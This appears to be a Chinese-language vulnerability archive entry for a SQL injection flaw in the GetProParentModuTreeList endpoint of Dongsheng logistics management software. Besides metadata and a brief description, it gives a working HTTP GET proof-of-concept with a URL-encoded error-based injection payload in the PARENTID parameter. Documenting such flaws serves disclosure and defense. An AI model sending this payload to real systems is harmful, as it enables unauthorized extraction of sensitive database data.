---
title: 东胜物流信息管理系统 GetProParentModuTreeList SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2024-06-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7238.html
biupoc_url: https://poc.biu.life/ti/Dt5ASur_KxSeSmQ6hXOAS3AHJnDrXJ-hqLE4uVBWnsml7SKlrcCs4CQybpuw35ob4LaggF0zFfrzKe-4uzrJuKLJI6k5JJSO6bqAvcpXcCkzeS2dzzHBpXFM4Wex6TMx1oE
references:
- https://www.ddpoc.com/DVB-2024-7238.html
---

# 东胜物流信息管理系统 GetProParentModuTreeList SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Dt5ASur_KxSeSmQ6hXOAS3AHJnDrXJ-hqLE4uVBWnsml7SKlrcCs4CQybpuw35ob4LaggF0zFfrzKe-4uzrJuKLJI6k5JJSO6bqAvcpXcCkzeS2dzzHBpXFM4Wex6TMx1oE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2024-06-06
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统GetProParentModuTreeList 存在SQL注入漏洞，攻击者可以通过该漏洞获取数据库敏感信息。

## PoC

```http
GET /MvcShipping/MsBaseInfo/GetProParentModuTreeList?PARENTID=%27+AND+4757+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%2898%29%2BCHAR%28122%29%2BCHAR%28120%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%284757%3D4757%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28106%29%2BCHAR%28113%29%29%29+AND+%27KJaG%27%3D%27KJaG HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_东胜物流信息管理系统-getproparentmodutreelist-sql注入漏洞.http`](../../pocs/2024/2024_东胜物流信息管理系统-getproparentmodutreelist-sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7238.html
